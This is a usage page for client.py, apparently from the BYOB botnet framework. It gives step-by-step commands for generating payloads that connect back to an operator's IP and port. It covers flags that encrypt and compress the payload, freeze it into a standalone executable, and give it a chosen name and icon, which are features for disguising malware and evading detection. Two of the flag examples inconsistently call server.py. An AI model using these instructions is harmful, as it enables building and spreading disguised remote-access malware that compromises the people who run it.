# client.py
* Open up a terminal, or a command prompt, and navigate to your BYOB folder (ex. `cd desktop/byob-master/byob`)<br><br>
* The syntax is `python client.py YourIp YourPort`<br><br>
* A simple command to generate a payload would be `python client.py 192.168.1.1 8080` where our external ip address is 192.168.1.1 and the port we wish to use is 8080<br>
* You must use the **same port** to start the server and generate the payload


### Arguments
* `--help` Shows a help message and exits (ex. `python client.py --help`)

* `--name` Assigns a name to the payload (ex. `python client.py --name ThisIsTheNameOfThePayload 192.168.1.1 8080`)

* `--icon` upload image to file name (ex. `python client.py --icon IconNameHere 192.168.1.1 8080`)
* `--encrypt` Encrypt the payload with a random 128-bit key embedded in the payload's stager (ex. `python server.py --encrypt 192.168.1.1 8080`)

* `--compress` Zip-compress into a self-extracting python script (ex. `python server.py --compress 192.168.1.1 8080`)

* `--freeze` compile client into a standalone executable for the current host platform (ex. `python client.py --freeze 192.168.1.1 8080`)

* `--version` show program's version number and exit (ex. `python client.py --version 192.168.1.1 8080`)<br><br>

* If you wish to use multiple parameters simply add them after each other separated by a space (ex. `python client.py --name TestBot --encrypt --compress --freeze 192.168.1.1 8080`)
### Module
* Select one or more modules to remotely import at run-time<br><br>
* The syntax is `python client.py YourIp YourPort module YourChoiceOfModule`<br><br>

### Examples
* Generate a basic Python payload: `python client.py 192.168.1.1 8080` where our external IP address is 192.168.1.1, the port we wish to use is 8080
* Generate an encrypted and compressed Python payload: `python client.py 192.168.1.1 8080 --encrypt --compress` where our external ip address is 192.168.1.1, the port we wish to use is 8080
* Generate a binary executable payload: `python client.py 192.168.1.1 8080 --freeze` where our external ip address is 192.168.1.1, the port we wish to use is 8080.

